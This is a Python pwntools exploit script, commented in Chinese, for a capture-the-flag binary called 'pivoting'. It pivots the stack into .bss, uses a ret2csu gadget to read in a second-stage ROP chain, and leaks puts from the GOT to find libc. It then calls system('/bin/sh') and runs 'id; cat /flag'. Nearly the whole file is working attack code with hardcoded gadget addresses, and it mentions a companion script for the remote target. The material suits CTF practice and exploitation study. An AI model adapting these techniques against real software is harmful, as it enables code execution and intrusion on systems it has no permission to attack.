#!/usr/bin/env python3
"""pivoting 本地调试版（Kali pwntools，glibc 2.41 本机）—— 栈迁移 + ret2csu + ret2libc
用法: bash ~/kali-run.sh 'python3 /home/kali/ctf/pivoting/exp.py'
远程打靶用同目录 exploit_remote.py（libc6_2.23-0ubuntu11_amd64）。
"""
from pwn import *
context(arch="amd64", os="linux", log_level="info")

elf = ELF("/home/kali/ctf/pivoting/pivoting")
libc = ELF("/lib/x86_64-linux-gnu/libc.so.6")   # 本地 Kali libc (glibc 2.41)，远程用 2.23 偏移

pop_rdi   = 0x401263
ret       = 0x401019
leave_ret = 0x4011fd
main      = 0x401176
puts_plt  = 0x401030
puts_got  = 0x404018
read_got  = 0x404028
csu_pop   = 0x40125a
csu_call  = 0x401240
bss_buf   = 0x4040a0
HI        = 0x404900      # 高位 bss（可写段 0x404000–0x405000）

def csu_read(fd, buf, size, rbp_after, ret_after):
    return flat([
        csu_pop, 0, 1, read_got, size, buf, fd,
        csu_call, 0,
        0, rbp_after, 0, 0, 0, 0,
        ret_after,
    ])

loader = flat([0, csu_read(0, HI, 0x400, HI, leave_ret)])

io = process("/home/kali/ctf/pivoting/pivoting")

def pivot_and_load(chain):
    io.recvuntil(b"Input1: \n")
    io.send(loader)
    io.recvuntil(b"Input2: \n")
    io.send(b"A"*0x10 + p64(bss_buf) + p64(leave_ret))
    io.send(chain)

# stage1: leak puts, return main
pivot_and_load(flat([0, pop_rdi, puts_got, puts_plt, main]))
leak = u64(io.recvuntil(b"\n", drop=True).ljust(8, b"\x00"))
libc_base = leak - libc.sym["puts"]
system = libc_base + libc.sym["system"]
bin_sh = libc_base + next(libc.search(b"/bin/sh"))
log.info("puts leak = %#x", leak)
log.info("libc base = %#x", libc_base)

# stage2: system("/bin/sh")
pivot_and_load(flat([0, pop_rdi, bin_sh, ret, system]))
io.sendline(b"echo PWNED; id; cat /flag")
io.interactive()
